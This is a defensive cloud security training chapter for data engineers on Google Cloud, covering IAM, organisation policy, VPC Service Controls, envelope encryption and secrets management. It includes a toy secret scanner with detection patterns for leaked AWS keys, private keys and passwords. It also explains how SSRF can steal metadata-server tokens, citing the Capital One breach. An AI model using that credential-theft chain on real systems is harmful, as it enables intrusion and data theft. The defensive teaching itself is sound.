This section is for a data engineer who already builds pipelines, warehouses and lakes on Google Cloud and now has to defend them. It assumes the earlier sections: identity and access (`iam`), cryptography (`crypto`), cloud networking (`cloudnet`) and host and container security (`hostsec`). You do not need to be a security specialist; you need to know which controls exist, which ones your own team must switch on, and how to show that they work.

**What you will be able to do afterwards**

- Explain the shared responsibility model and name the handful of mistakes behind most cloud data breaches.
- Describe a Google Cloud landing zone: organisation policies, IAM, VPC Service Controls and audit logs, and what each one stops.
- Explain envelope encryption, the difference between Google-managed keys, CMEK and external keys, and what key rotation does and does not change.
- Remove secrets from code and environment files, and choose between Secret Manager, Vault and keyless workload identity.
- Write a small checker that finds public buckets, open ports and over-privileged roles in exported configuration, and know which managed tools do the same at scale.
- Classify data, protect it in BigQuery with row policies, policy tags, masking and authorised views, and secure Kafka, Spark and Airflow settings.
- Explain how GDPR, CCPA, PCI DSS and HIPAA change engineering work (erasure, retention, audit evidence), and spot data exfiltration and AI-specific risks such as prompt injection.

**The big picture.** A cloud account is a set of APIs, and every API call is a request from an identity. So cloud security is mostly three questions asked over and over. **Who** may call this API (identities and IAM)? **What** may they reach and where may data go (policies, perimeters, network paths)? **Can we prove what happened** (audit logs, detection)? Encryption and secret handling protect the data and credentials when the first two questions are answered wrongly. The rest of this section applies those questions first to the platform (the first group) and then to the data that sits on it (the second group). Hold on to one habit: almost every cloud breach you will read about is a **configuration or credential failure**, not a broken cipher.

Each topic follows the usual order: plain words, explanation, Go deeper, Check yourself, and resources to learn more.

> **Pitfall:** In this section some commands are for `gcloud`, `terraform` or `kubectl` against a cloud account. They are shown as text and labelled "not run", because this guide was written without using any cloud account. Everything marked as run was executed on a laptop with Python and a short-lived local container, on files generated for the exercise. Never test a scanner or an attack technique against a project you do not own.

## Securing the cloud

This group covers the platform layer. You start with the model that says who is responsible for what, then the guardrails Google Cloud gives you at organisation level, then the two controls that protect everything else when something slips: encryption keys you can govern, and secrets that never live in code. The group ends with the misconfigurations that cause most real incidents and how to find them before anyone else does.

[[fig:cloudsec_shared]]

### The shared responsibility model and cloud attack surface

::: plain
Renting a flat is a good picture. The landlord looks after the building, the roof, the lifts and the main door lock. You look after your own front-door key, who you give copies to, and what you leave lying on the table. If you hand your key to a stranger, it is not the landlord's fault. The cloud works the same way: Google secures the data centres and the platform, and you secure your accounts, your settings and your data.
:::

**What the model says.** Every major cloud provider publishes a **shared responsibility model**. The provider is responsible for security **of** the cloud: buildings, hardware, the hypervisor (the software that splits a server into virtual machines), the network backbone and the managed service code. You are responsible for security **in** the cloud: which identities exist, what they may do, how services are configured, what data you put there and who can see it. The line moves with the service type, as the figure above shows.

| Service type | Example | Provider secures | You secure |
|---|---|---|---|
| IaaS | Compute Engine VM | Hardware, hypervisor, network | Guest OS patches, firewall rules, software, data, IAM |
| Managed platform | GKE, Dataproc, Cloud Run | Control plane, node images (depending on mode) | Workload config, images, RBAC, secrets, data, IAM |
| Fully managed | BigQuery, Pub/Sub, Cloud Storage | The service itself | Who has access, sharing, encryption choices, data content |
| SaaS | Workspace, a BI tool | Almost everything | Accounts, MFA, sharing settings, what you store |

Google also uses the term **shared fate**: the provider publishes hardened blueprints, secure defaults and tooling so customers succeed, instead of only drawing a line and leaving. It does not change your obligations, and the official page on it is in the resources.

**The attack surface.** The **attack surface** is every place an attacker could try to get in. In a cloud account it is larger and more abstract than a server room:

- **Control plane APIs.** Anyone who holds a valid credential can call them from anywhere on the internet. Credentials are the new perimeter.
- **Identities.** Users, groups, **service accounts** (non-human identities that pipelines and VMs use), and their keys and tokens.
- **Data plane endpoints.** Buckets, datasets, databases and topics, each with its own access rules.
- **Network exposure.** Public IP addresses, open firewall ports, load balancers.
- **Workloads.** VMs, containers and functions, and the metadata service they can call for tokens.
- **The software supply chain.** Images, libraries, CI/CD systems and Terraform modules.
- **Third parties.** SaaS tools and partner accounts you have granted access.

**Why breaches happen.** Public incident reports and the cloud threat reports from the big providers keep naming the same causes. In rough order of how often they show up in data incidents: leaked or stolen credentials (keys in code repositories, phishing of a user with broad rights), **misconfiguration** (a public bucket, an open database port), over-privileged identities, unpatched internet-facing software, and weak detection that leaves an intruder days of free time. A famous example is the 2019 Capital One incident: a misconfigured web application firewall was tricked into making a request to the cloud metadata service, returning credentials of a role that could read far too many storage buckets. The lesson is about **chains**: a small flaw (request forgery) plus a broad role equals a large leak. Each link you harden shortens the chain.

**A first practical step.** Ask of any new system: which identities can touch the data, what would each of them be able to do if stolen, and what would we see if they did? The next topics give you the tools to answer all three.

> **Pitfall:** "The cloud is secure because the provider is certified" confuses two layers. A provider's ISO 27001 or SOC 2 report covers the provider's part. Your own account still needs its own controls, and your auditor will ask for evidence of them.

> **Tip:** Write down the responsibility split for each service you use in a simple table (as above) and keep it with the design document. It turns vague discussions in reviews into concrete checks.

::: deeper
**A sandbox experiment: what a misconfiguration checker looks at.** Before reading Google's tooling, it helps to see how little a checker needs. The script below reads a JSON file shaped like exported IAM bindings, firewall rules and bucket settings, and reports findings. The file was generated for this exercise (the project and account names are invented placeholders), and the script was run locally; no cloud account was used.

```python
import json, sys
cfg = json.load(open(sys.argv[1]))
findings = []
BROAD = {"roles/owner", "roles/editor"}
for b in cfg["iam"]["bindings"]:
    for m in b["members"]:
        if m in ("allUsers", "allAuthenticatedUsers"):
            findings.append(("CRITICAL", f"{b['role']} granted to {m}"))
        elif b["role"] in BROAD:
            findings.append(("HIGH", f"primitive role {b['role']} for {m}"))
        elif m.endswith("@gmail.com"):
            findings.append(("MEDIUM", f"consumer account {m} has {b['role']}"))
# ... firewall and bucket checks follow the same pattern (full script in the topic on misconfigurations)
```

The next sections reuse and extend this script, so it is shown in full under "Cloud misconfigurations". The point here is the attack-surface view: every line of that file is one of the surfaces listed above.

**Threat modelling in one page.** A quick method for a pipeline is STRIDE applied to each arrow of the data flow diagram: Spoofing (is the caller who it claims?), Tampering (can data be changed in transit or at rest?), Repudiation (do we have logs?), Information disclosure (who can read it?), Denial of service (can a single job or tenant starve others?) and Elevation of privilege (can a low role become a high one, for instance by impersonating a service account?). Ten minutes with a whiteboard finds most of the chains described above.

**Service accounts are the soft spot.** On Google Cloud a principal that can **impersonate** a service account (through the Service Account Token Creator or User roles) effectively holds all of that account's permissions. Broad basic roles such as Editor, attached by default to some legacy default service accounts, turn a single compromised VM into project-wide access. This is why organisation policy controls around service accounts (next topic) matter so much.

> **Interview:** "Explain the shared responsibility model." The provider secures the cloud itself: facilities, hardware, virtualisation and the managed service code. The customer secures what they put in it: identities and access, configuration, network exposure, guest operating systems where they manage them, and above all the data. The boundary moves with the service: a managed warehouse leaves the customer with access control and data, while a VM leaves them the operating system too. Compliance certificates from the provider do not cover the customer's side.

> **Interview:** "What are the most common causes of cloud data breaches, and how would you reduce them?" Stolen or leaked credentials, misconfigured storage or network exposure, and over-privileged identities. Reduce them with keyless authentication or short-lived credentials, organisation policies that block public access by default, least-privilege roles, continuous configuration scanning, and audit logs with alerts so misuse is noticed quickly.
:::

::: check
?? What does the customer always remain responsible for, even on a fully managed service such as BigQuery?
The data itself, the identities and permissions that reach it, and how it is shared or exported. The provider runs the service, but cannot know who should see which table.

?? Why is a leaked service account key often worse than a leaked user password?
It is a long-lived credential for a non-human identity, often with broad roles, no MFA, and no person watching the account. Anyone holding the file can use it from anywhere until it is revoked.

?? Name three parts of the cloud attack surface that a traditional data-centre audit would not list.
Control plane APIs reachable over the internet, service account keys and tokens, and public buckets or datasets. Also acceptable: the instance metadata service and CI/CD credentials.
:::

::: resources
- Docs: [Shared responsibility and shared fate on Google Cloud](https://cloud.google.com/architecture/framework/security/shared-responsibility-shared-fate) · the official description of the split and of shared fate
- Docs: [Google infrastructure security design overview](https://cloud.google.com/docs/security/infrastructure/design) · what Google secures underneath you
- Article: [Capital One data theft impacts 106 million people](https://krebsonsecurity.com/2019/07/capital-one-data-theft-impacts-106m-people/) · Krebs on Security on the 2019 incident
- Video: [Cloud Security: Shared Responsibility, Shared Fate, Shared Faith?](https://www.youtube.com/watch?v=-IoDKKuM9gc) · Google Cloud security podcast episode on the model
- Video: [The Firewall Was the Way In: The Capital One Hack](https://www.youtube.com/watch?v=E_-pSuju-7Q) · how request forgery and a broad role chained together
- Lab: [flaws.cloud](http://flaws.cloud/) · a free, deliberately vulnerable AWS training target by its author; read about it before you play, and use only what the site allows
:::

### Google Cloud security foundations: organisation policy, IAM, VPC Service Controls and audit logs

::: plain
Picture a company building with a head office that sets house rules for every floor: no propped-open fire doors, no visitors without badges. Each floor then decides which of its staff may enter which rooms. Finally, a security gate around the records room checks that even a properly badged person cannot walk out with the files. Organisation policies are the house rules, IAM is the badge system, VPC Service Controls is the gate, and audit logs are the camera recordings.
:::

**The resource hierarchy.** Google Cloud arranges resources in a tree: **Organisation** at the top, **folders** under it, **projects** under those, and resources (buckets, datasets, VMs) inside projects. Policies are **inherited** downwards: whatever you set at the organisation applies to everything below unless a lower level is allowed to change it. A sound **landing zone** (the prepared foundation you deploy workloads into) uses this tree to separate environments such as production and development, and to keep shared services (logging, networking, security tooling) in their own projects.

[[fig:cloudsec_perimeter]]

**Organisation Policy: what is allowed at all.** The Organisation Policy Service applies **constraints**, which are guardrails on configuration, independent of who is asking. Even an Owner cannot create a resource the policy forbids. Constraints you will meet most often are:

| Constraint | Effect |
|---|---|
| `iam.disableServiceAccountKeyCreation` | Nobody can create downloadable service account keys |
| `storage.publicAccessPrevention` | Buckets cannot be made public |
| `iam.allowedPolicyMemberDomains` | IAM grants only to identities from listed domains |
| `compute.vmExternalIpAccess` | Limits which VMs may have public IP addresses |
| `gcp.resourceLocations` | Data may be created only in approved regions (residency) |
| `compute.requireOsLogin` | SSH uses IAM-controlled OS Login instead of loose keys |
| `compute.skipDefaultNetworkCreation` | New projects do not get the permissive default network |

Google now enforces a baseline of secure-by-default constraints (for example, blocking service account key creation) on organisations created from May 2024 onwards, according to its documentation; older organisations must turn them on themselves. Check the console, or run `gcloud org-policies list --organization=ORG_ID` (not run here), on your own organisation.

A constraint is applied like this (not run, it needs a real organisation):

```bash
# NOT RUN: requires an organisation and the Organisation Policy Administrator role
gcloud org-policies set-policy policy.yaml --organization=ORG_ID
# policy.yaml
#   name: organizations/ORG_ID/policies/storage.publicAccessPrevention
#   spec:
#     rules:
#     - enforce: true
```

**IAM: who may act.** From the `iam` section you know the parts: a **principal** gets a **role** (a bundle of permissions) on a **resource**. Three rules matter for data platforms. Prefer **predefined** or custom roles over the primitive roles Owner, Editor and Viewer, which are far too broad. Grant to **groups** rather than individuals, so leavers are handled in one place. Grant at the **lowest level** that works (a dataset, not the project). IAM also supports **conditions** (for example, expire this grant on a date) and **deny policies** that override allows.

**VPC Service Controls: where data may go.** IAM decides who can call the API, but a stolen credential passes that test. **VPC Service Controls** draws a **service perimeter** around projects and services such as BigQuery and Cloud Storage. Requests that cross the boundary are blocked unless an **access level** (for example, the request comes from a corporate IP range or a managed device) or an **ingress or egress rule** allows them. It is the main defence against **exfiltration** (data being copied out): even with valid credentials, a copy to a bucket in a project outside the perimeter fails. Start in **dry-run mode**, which logs what would be blocked without blocking it, because perimeters are easy to get wrong and break legitimate pipelines.

**Audit logs: what happened.** Cloud Audit Logs has several types:

| Log type | What it records | Default |
|---|---|---|
| Admin Activity | Changes to configuration and permissions | Always on, cannot be disabled |
| Data Access | Reads and writes of data and metadata | Off by default except for BigQuery; enable per service |
| System Event | Google-initiated changes | Always on |
| Policy Denied | Requests blocked by security policy | On by default |

Logs land in log buckets; the default bucket keeps entries for 30 days unless you change it. For investigations and compliance you normally add a **log sink** that copies them to a separate, locked project (Cloud Storage or BigQuery) with longer retention, so an intruder who compromises a workload project cannot erase the evidence.

> **Pitfall:** Enabling Data Access logs everywhere for every service can be expensive in volume. Enable them for the services that hold your sensitive data first, and use exemptions for noisy service accounts instead of switching the logs off.

> **Tip:** Google publishes an opinionated **security foundations blueprint** (Terraform) that sets up the hierarchy, policies, logging and networking. Read it even if you do not deploy it: it shows what a reasonable baseline contains.

::: deeper
**How policy evaluation combines.** For one request, Google Cloud checks IAM allow policies, IAM deny policies, principal access boundaries (where used) and, for supported services, VPC Service Controls. All of them must agree: one deny anywhere wins. Organisation policy is evaluated at resource creation and configuration time, not per read request, so it cannot stop a legitimate user from reading data. That is why the layers are complementary and none is a substitute for another.

**Sandbox: reading a policy the way a reviewer would.** Policies are data, so a reviewer can check them with code. The example below uses the same checker described in the misconfiguration topic against invented bindings. On the generated file it reported a public-read binding, an `allAuthenticatedUsers` grant (any Google account in the world), primitive roles and a consumer Gmail address with warehouse access. Those are exactly the grants that `iam.allowedPolicyMemberDomains` would have rejected at creation time.

**Perimeter design notes.** Put data projects (lake, warehouse) inside one perimeter and allow pipelines in through explicit ingress rules tied to service accounts, not through broad IP ranges. Include the shared services that move data (Dataflow, Composer) in the same perimeter or allow them by rule. Test with dry run, read the violation entries in the audit logs, and only then enforce. Perimeters do not cover every Google service and some features have known limitations, so check the supported products table for each service you use.

**Decision: folders or projects for isolation?** Projects are the strong boundary (quota, IAM, billing, network), folders are the policy attachment points. Production data should never share a project with experiments.

> **Interview:** "How would you stop a compromised service account from copying data out of BigQuery to an attacker's bucket?" Layer the controls. Least-privilege roles limit what the account can read. A VPC Service Controls perimeter blocks calls that move data to resources outside it, even with valid credentials. Organisation policy can forbid service account keys so the credential cannot leave the platform, and Data Access audit logs with alerts show unusual exports. No single control is enough, because each answers a different question.

> **Interview:** "Organisation policy versus IAM?" IAM answers who may do an action on a resource. Organisation policy restricts what configurations are allowed for anyone, including owners, for example forbidding public buckets or service account keys. They work together: policy sets the boundaries, IAM grants within them.
:::

::: check
?? Why is a VPC Service Controls perimeter useful if IAM already restricts who can read a table?
IAM trusts any holder of valid credentials. A stolen credential that IAM allows can still be stopped from copying data to a resource outside the perimeter, because the perimeter checks where the request comes from and goes to.

?? Which audit log type is always on and cannot be disabled, and which one usually needs to be enabled for data reads?
Admin Activity logs are always on. Data Access logs are off by default for most services (BigQuery is the notable exception) and must be enabled for the services holding sensitive data.

?? What does dry-run mode do for a service perimeter?
It evaluates the perimeter and logs violations without blocking any requests, so you can find pipelines that would break before you enforce it.
:::

::: resources
- Docs: [Organization Policy Service overview](https://cloud.google.com/resource-manager/docs/organization-policy/overview) · constraints, inheritance and how to apply them
- Docs: [Use IAM securely](https://cloud.google.com/iam/docs/using-iam-securely) · Google's own least-privilege checklist
- Docs: [VPC Service Controls overview](https://cloud.google.com/vpc-service-controls/docs/overview) · perimeters, access levels, dry run
- Docs: [Cloud Audit Logs overview](https://cloud.google.com/logging/docs/audit) · the log types and their defaults
- Docs: [Enterprise foundations blueprint](https://cloud.google.com/architecture/security-foundations) · a reference landing zone with Terraform
- Article: [Best practices for enterprise organizations](https://cloud.google.com/docs/enterprise/best-practices-for-enterprise-organizations) · Google's guidance on hierarchy and policy
- Video: [What is Google Cloud's Organization Policy Service?](https://www.youtube.com/watch?v=23cgo7dgjEE) · a short introduction
- Video: [How to secure your cloud with VPC Service Controls](https://www.youtube.com/watch?v=5lcrA3sANHk) · perimeters explained
:::

### Encryption in the cloud: KMS, CMEK, envelope encryption and Confidential computing

::: plain
Think of a hotel safe for your documents. The documents sit in a locked box (fast, big, in your room), and the small key to that box lives in the hotel's reception vault, which keeps a record of every time someone asks for it. If you want to change who can open the box, you change the key at reception and you never have to repack the documents. That is **envelope encryption**: a data key locks the data, and a master key in a key service locks the data key.
:::

**Three states of data.** Data is **at rest** (on disks, in buckets, in backups), **in transit** (moving across a network) or **in use** (being processed in memory). Google Cloud encrypts data at rest by default with AES-256 and encrypts traffic between its facilities; you add TLS on your own connections. The question for you is rarely "is it encrypted?" and nearly always "**who holds and controls the key?**", because that decides who can be forced or tricked into decrypting, and how fast you can cut access off.

**Envelope encryption.** Encrypting a 5 TB table directly with a key held in a service would mean sending 5 TB to the service. Instead:

1. Generate a random **data encryption key** (DEK) locally, for each object or chunk.
2. Encrypt the data with the DEK (symmetric, fast, for example AES-256-GCM).
3. Ask the key service to **wrap** (encrypt) the DEK with a **key encryption key** (KEK) that never leaves the service.
4. Store the wrapped DEK next to the ciphertext and discard the plain DEK.

To read, you send the small wrapped DEK to the service, IAM is checked, the call is written to the audit log, and you get the DEK back. Google's storage systems use this layered design internally, and Cloud KMS lets you use it yourself.

[[fig:cloudsec_envelope]]

**A runnable model.** The script below models the pattern on a laptop, with OpenSSL (AES-256 in CTR mode, used only to illustrate; real systems use an authenticated mode such as AES-GCM) doing the encryption and Python standing in for the KMS. It encrypts about 1.1 MB, wraps the data key, rotates the master key by re-wrapping only the data key, and shows that the ciphertext did not change.

```python
import os, subprocess, hashlib
def ssl(*a, data=None):
    return subprocess.run(["openssl", *a], input=data, capture_output=True, check=True).stdout
def enc(key, iv, data): return ssl("enc","-aes-256-ctr","-K",key.hex(),"-iv",iv.hex(), data=data)
kek_v1 = os.urandom(32); kek_v2 = os.urandom(32)        # "inside the KMS"
def wrap(kek, dek):    iv=os.urandom(16); return iv + enc(kek, iv, dek)
def unwrap(kek, blob): return enc(kek, blob[:16], blob[16:])
plaintext = b"customer_id,email\n1,asha@example.com\n2,ben@example.com\n" * 20000
dek = os.urandom(32); iv = os.urandom(16)
ciphertext = enc(dek, iv, plaintext)
wrapped_v1 = wrap(kek_v1, dek)
print("plaintext bytes   :", len(plaintext))
print("ciphertext bytes  :", len(ciphertext), " sha256:", hashlib.sha256(ciphertext).hexdigest()[:16])
print("wrapped DEK bytes :", len(wrapped_v1))
assert enc(unwrap(kek_v1, wrapped_v1), iv, ciphertext) == plaintext
print("decrypt with KEK v1: ok")
wrapped_v2 = wrap(kek_v2, unwrap(kek_v1, wrapped_v1))    # rotation: re-wrap only the key
print("after rotation, ciphertext untouched, sha256:", hashlib.sha256(ciphertext).hexdigest()[:16])
assert enc(unwrap(kek_v2, wrapped_v2), iv, ciphertext) == plaintext
print("decrypt with KEK v2: ok")
```

Output (keys are random, so the hash value changes on every run; the sizes and the fact that the hash is identical before and after rotation do not):

```text
plaintext bytes   : 1100000
ciphertext bytes  : 1100000  sha256: 0f404faf2784c996
wrapped DEK bytes : 48
decrypt with KEK v1: ok
after rotation, ciphertext untouched, sha256: 0f404faf2784c996
decrypt with KEK v2: ok
```

The 1.1 MB was never sent anywhere; only a 48-byte blob would travel to a KMS.

**Who holds the key: four options on Google Cloud.**

| Option | Key held by | Your control | Typical reason |
|---|---|---|---|
| Google default encryption | Google | None, automatic | Good baseline for most data |
| **CMEK** (customer-managed encryption keys) | You manage the key in Cloud KMS; Google services use it | Rotate, disable, destroy, grant use by IAM | Compliance, ability to cut access |
| **Cloud HSM** | Key in a hardware security module, still in Cloud KMS | As CMEK, plus hardware protection | Regulations that require HSMs |
| **Cloud EKM** | Key held in an external key manager outside Google | You can revoke at the source | Strict sovereignty or separation of duties |

CMEK is switched on per service resource (a BigQuery dataset, a Cloud Storage bucket, a Compute Engine disk). A set of organisation policy constraints (`gcp.restrictNonCmekServices`) can require it. Cloud KMS organises keys in **key rings** inside a location; a **key** has **versions**, and one version is primary. Customer-supplied keys (CSEK) exist only for a few services and are usually not the right choice.

**Rotation.** Automatic rotation creates a new key **version** on a schedule and makes it the primary for new encryption. Old versions stay enabled so existing data still decrypts; data is **not** re-encrypted automatically. Rotation limits how much data sits under one key version and shortens the time a leaked version matters. Symmetric keys in Cloud KMS support automatic rotation; asymmetric keys do not, per the docs. **Destroying** a key version schedules destruction (a 30-day default delay that you can restore within), after which everything encrypted only under it is unrecoverable. That is both the power of CMEK and its main danger.

**Confidential computing.** The third state, data in use, is protected by hardware. A **Confidential VM** uses CPU features (AMD SEV or Intel TDX, depending on machine type) to keep memory encrypted so even the host operating system and Google's hypervisor cannot read it. It helps with sensitive processing and with proving to a client that no one can look inside. There are Confidential options for GKE nodes and for some data services. It has limits: it does not fix a vulnerable application, and machine-type choice affects availability.

> **Pitfall:** "We use CMEK, so Google cannot read our data" overstates it. While the key is enabled and the service is authorised to use it, the service decrypts data to process it. CMEK gives you the power to revoke and the evidence of key use in audit logs; it does not stop your own over-privileged users.

> **Tip:** Make **key use** visible: grant `cloudkms.cryptoKeyEncrypterDecrypter` only to the specific service agents and service accounts that need it, keep key administration (`cloudkms.admin`) with a different group, and enable Data Access audit logs for Cloud KMS.

::: deeper
**GCM nonce limits: a calculation worth knowing.** AES-GCM needs a unique nonce (number used once) for each message under one key. With random 96-bit nonces, collisions follow the birthday bound: about n squared over 2 to the 97th power. Reuse breaks both confidentiality and integrity. The script below computes the probability of any repeat across n messages with one key.

```python
import math
space = 2**96
for n in (2**20, 2**32, 2**40):
    p = -math.expm1(-n*(n-1)/(2*space))
    print(f"n=2^{int(math.log2(n))}: P(collision) ~ {p:.3e}")
```

```text
n=2^20: P(collision) ~ 6.939e-18
n=2^32: P(collision) ~ 1.164e-10
n=2^40: P(collision) ~ 7.629e-06
```

NIST guidance for random-nonce GCM limits a key to 2 to the 32 invocations, where the chance is about 1 in 10 billion. This is exactly why envelope encryption generates a fresh DEK per object: no single key ever gets close to the limit. Google's own guidance for DEKs says the same: generate a new DEK for every write.

**Key hierarchy and blast radius.** A compromised DEK exposes one object. A compromised KEK exposes everything wrapped by it, so KEKs sit in a service with IAM, audit and optional HSM protection. Use separate keys per environment and per data domain: disabling the key for one dataset must not stop unrelated pipelines.

**Crypto-shredding.** Destroying a key makes all data under it unreadable, even in backups and replicas you cannot find. It is a legitimate technique for deletion in systems where physical deletion is hard. The privacy topic later uses it for erasure requests. Because the operation is irreversible after the grace period, guard it with organisation policy (minimum destroy delay) and dual approval.

**Data in transit in a pipeline.** Google encrypts traffic inside its network, but your own services (Kafka brokers, JDBC to databases, HTTP between microservices) need TLS you configure. Mutual TLS adds a client certificate so each side proves identity.

**Version note.** Confidential computing options, supported machine types and supported services change quickly. Check the Confidential VM documentation for the current list before you promise a design.

> **Interview:** "What is envelope encryption and why use it?" Data is encrypted with a random data key, and that data key is encrypted (wrapped) by a key held in a KMS. Only the small data key travels to the KMS, so large data is never sent, rotation of the master key means re-wrapping keys instead of re-encrypting data, and each object can have its own key to limit the blast radius.

> **Interview:** "What does key rotation actually do, and what does it not do?" It creates a new key version used for new encryption and limits how much data sits under one version. It does not re-encrypt existing data automatically and does not help if an attacker already has a permission to use the key, because they can simply ask the KMS to decrypt.
:::

::: check
?? Why encrypt data with a DEK instead of sending it straight to the KMS?
The KMS would have to receive all the data, which is slow and costly, and it limits size per call. With envelope encryption only the small DEK is sent to the KMS, while bulk encryption happens locally.

?? You disable the CMEK key of a BigQuery dataset. What happens to queries?
Reads of data protected by that key fail, because BigQuery can no longer unwrap the data keys. Re-enabling the key version restores access; destroying it after the grace period does not.

?? Name the three states of data and one control for each.
At rest: disk or bucket encryption with a KMS key. In transit: TLS or mutual TLS. In use: Confidential VMs or Confidential GKE nodes (hardware memory encryption).
:::

::: resources
- Docs: [Envelope encryption with Cloud KMS](https://cloud.google.com/kms/docs/envelope-encryption) · DEK and KEK best practices
- Docs: [Default encryption at rest](https://cloud.google.com/docs/security/encryption/default-encryption) · how Google encrypts by default
- Docs: [Key rotation in Cloud KMS](https://cloud.google.com/kms/docs/key-rotation) · automatic and manual rotation, re-encryption
- Docs: [About Confidential VMs](https://cloud.google.com/confidential-computing/confidential-vm/docs/about-cvm) · what is protected and on which hardware
- Spec: [NIST SP 800-57 Part 1: Key management](https://csrc.nist.gov/pubs/sp/800/57/pt1/r5/final) · the reference for key lifetimes and rotation
- Video: [How to use customer-managed keys (CMEK)](https://www.youtube.com/watch?v=gniNe_ZxdJU) · Google Cloud walkthrough
- Article: [Cloudflare Learning Center: What is encryption?](https://www.cloudflare.com/learning/ssl/what-is-encryption/) · a plain primer on symmetric and asymmetric keys
- Video: [Encryption on Google Cloud: Default, CMEK, Cloud HSM, EKM and Envelope Encryption](https://www.youtube.com/watch?v=I8lGxEo8gMM) · the options compared
:::

### Secrets management: Secret Manager, Vault and workload identity

::: plain
A secret is a key, and the worst place to keep a key is taped to the front door. Putting a database password in code or in an environment file is exactly that: anyone who sees the code, the repository history or the container image has the key. A secret store is a locker with a guest book: keys are kept inside, only named people and services can take one, and every visit is written down. The even better trick is to give out no keys at all: the building recognises you by who you are.
:::

**What counts as a secret.** Passwords, API keys, OAuth client secrets, database connection strings, TLS private keys, service account key files, signing keys and webhooks with tokens in the URL. Anything that lets someone act as you.

**Where secrets leak.** Source code and its **git history** (deleting a file later does not remove it from past commits), `.env` files committed by accident, CI logs, container images (a secret copied into a layer stays in that layer), notebooks, tickets and chat. Public repositories are scanned by automated bots within minutes of a push, so a leaked cloud key is usually abused quickly.

**Finding them: a scanner you can read.** Secret scanners such as Gitleaks and TruffleHog combine **patterns** (for example, AWS access key ids start with `AKIA`) with **entropy** (random-looking strings have more bits per character than words). The script below is a toy version, run locally against a folder of invented files with fake values (the AWS key is the public example key from the AWS documentation, which is not a real credential).

```python
import re, sys, math, pathlib
RULES = {
 "AWS access key id": re.compile(r"\bAKIA[0-9A-Z]{16}\b"),
 "private key block": re.compile(r"-----BEGIN (?:RSA |EC )?PRIVATE KEY-----"),
 "service account key file": re.compile(r'"type":\s*"service_account"'),
 "hard-coded password": re.compile(r'(?i)(password|passwd|secret|token)\w*\s*[=:]\s*["\'][^"\']{8,}["\']'),
 "webhook URL": re.compile(r"https://hooks\.\S+/services/\S+"),
}
def entropy(s):
    return -sum(s.count(c)/len(s)*math.log2(s.count(c)/len(s)) for c in set(s))
hits = 0
for p in sorted(pathlib.Path(sys.argv[1]).rglob("*")):
    if not p.is_file(): continue
    for n, line in enumerate(p.read_text().splitlines(), 1):
        for name, rx in RULES.items():
            if rx.search(line):
                hits += 1; print(f"{p.name}:{n}: {name}")
        for tok in re.findall(r"[A-Za-z0-9+/=_-]{20,}", line):
            if entropy(tok) > 4.0: print(f"{p.name}:{n}: high-entropy string ({entropy(tok):.2f} bits/char)"); hits += 1
print(hits, "hits")
```

```text
deploy.env:1: webhook URL
deploy.env:1: high-entropy string (4.23 bits/char)
key.json:1: private key block
key.json:1: service account key file
settings.py:2: hard-coded password
settings.py:3: AWS access key id
6 hits
```

Notice what it did **not** flag: `API_TOKEN = os.environ["API_TOKEN"]`, which reads from the environment and holds no literal. It also flagged the random-looking tail of the webhook URL as high-entropy, a second hit on the same line: entropy rules are noisy, which is why real tools add allow-lists and verification (trying the key against the provider). Run a scanner as a pre-commit hook and again in CI, and scan history once.

**Secret Manager on Google Cloud.** A managed store for secrets with **versions**, IAM on each secret, automatic replication, audit logs, and optional rotation notifications through Pub/Sub. Your code fetches a secret at start-up or on demand. Access is granted with the `roles/secretmanager.secretAccessor` role on the specific secret, to the workload's own service account:

```bash
# NOT RUN: needs a Google Cloud project and credentials
gcloud secrets create db-password --replication-policy=automatic
printf '%s' "$NEW_PASSWORD" | gcloud secrets versions add db-password --data-file=-
gcloud secrets add-iam-policy-binding db-password \
  --member="serviceAccount:etl@PROJECT.iam.gserviceaccount.com" \
  --role="roles/secretmanager.secretAccessor"
```

Read by **version** (pin a number in production so a bad rotation does not break everything at once, and use `latest` only where you accept that). Services such as Cloud Run and GKE can also mount secrets as files or environment variables, with the caveat that environment variables are visible to anyone who can read the process environment or a crash dump.

**HashiCorp Vault.** An open-source (and commercial) secrets platform that runs anywhere. Beyond static secrets, its strength is **dynamic secrets**: Vault creates a database user or a cloud credential on request with a **lease** (a time to live), and revokes it when the lease ends. A leaked dynamic credential is useful for minutes, not months. Vault also offers encryption as a service (a transit engine), PKI (short-lived certificates) and many authentication methods. It costs you an extra system to run, unseal and back up, so many Google Cloud teams start with Secret Manager and add Vault for multi-cloud or dynamic database credentials.

**Best of all: no stored secret.** The most secure secret is the one that does not exist. **Workload identity** lets a workload prove who it is and receive a short-lived token:

- A VM, Cloud Run service or Dataflow job attached to a **service account** gets tokens from the metadata server, with no key file.
- **Workload Identity Federation** lets external systems (GitHub Actions, AWS, Azure, any OIDC or SAML provider) exchange their own identity token for a short-lived Google token. CI no longer needs a downloaded service account key.
- **GKE Workload Identity** maps a Kubernetes service account to a Google service account, so a pod gets only its own permissions rather than the node's.

Together with the organisation policy that forbids service account key creation, this removes the largest class of credential leak.

> **Pitfall:** Rotating a secret in the store does not update applications that cached the old value. Design clients to re-read on failure, and test rotation before you need it in an emergency.

> **Tip:** When a secret has leaked, **revoke first, then clean up**. Rotating the credential matters more than rewriting git history; history rewriting only reduces future exposure of an already-compromised value.

::: deeper
**Metadata server risk.** Because workload identity hands tokens to anything that can call the metadata endpoint, a flaw such as server-side request forgery (SSRF) in an application can let an attacker ask for the token. Mitigations: require the metadata header (cloud metadata services already require a custom header on current versions), block metadata access from containers that do not need it, use one service account per workload with minimal roles, and validate outbound URLs in applications.

**Short-lived versus long-lived.** A downloaded service account key has no expiry by default and works from anywhere. An access token from the metadata server or federation lasts about an hour. Reducing credential lifetime is a risk control on its own: the window to abuse a leaked token shrinks from unlimited to minutes.

**Vault basics you should know for interviews.** Vault starts **sealed**: the master key is split using Shamir's secret sharing and a quorum of key shares (or an auto-unseal using a cloud KMS) is needed to unseal it. Secrets engines generate or store secrets (key-value, database, cloud credentials, transit); auth methods identify clients (Kubernetes, cloud IAM, OIDC, AppRole); policies grant paths. Commands below are standard Vault CLI syntax and are **not run** here:

```bash
# NOT RUN: requires a Vault server
vault kv put secret/etl/db password="example-only"
vault read database/creds/readonly   # returns a username and password with a lease
```

**Environment variables versus files versus API.** Environment variables are easy but leak into child processes, debug output and crash reports. Mounted files with tight permissions are slightly better. Fetching through an API with workload identity keeps the secret out of the image and deployment manifest entirely, but adds a dependency and a latency to start-up. Choose per risk; never bake a secret into an image layer.

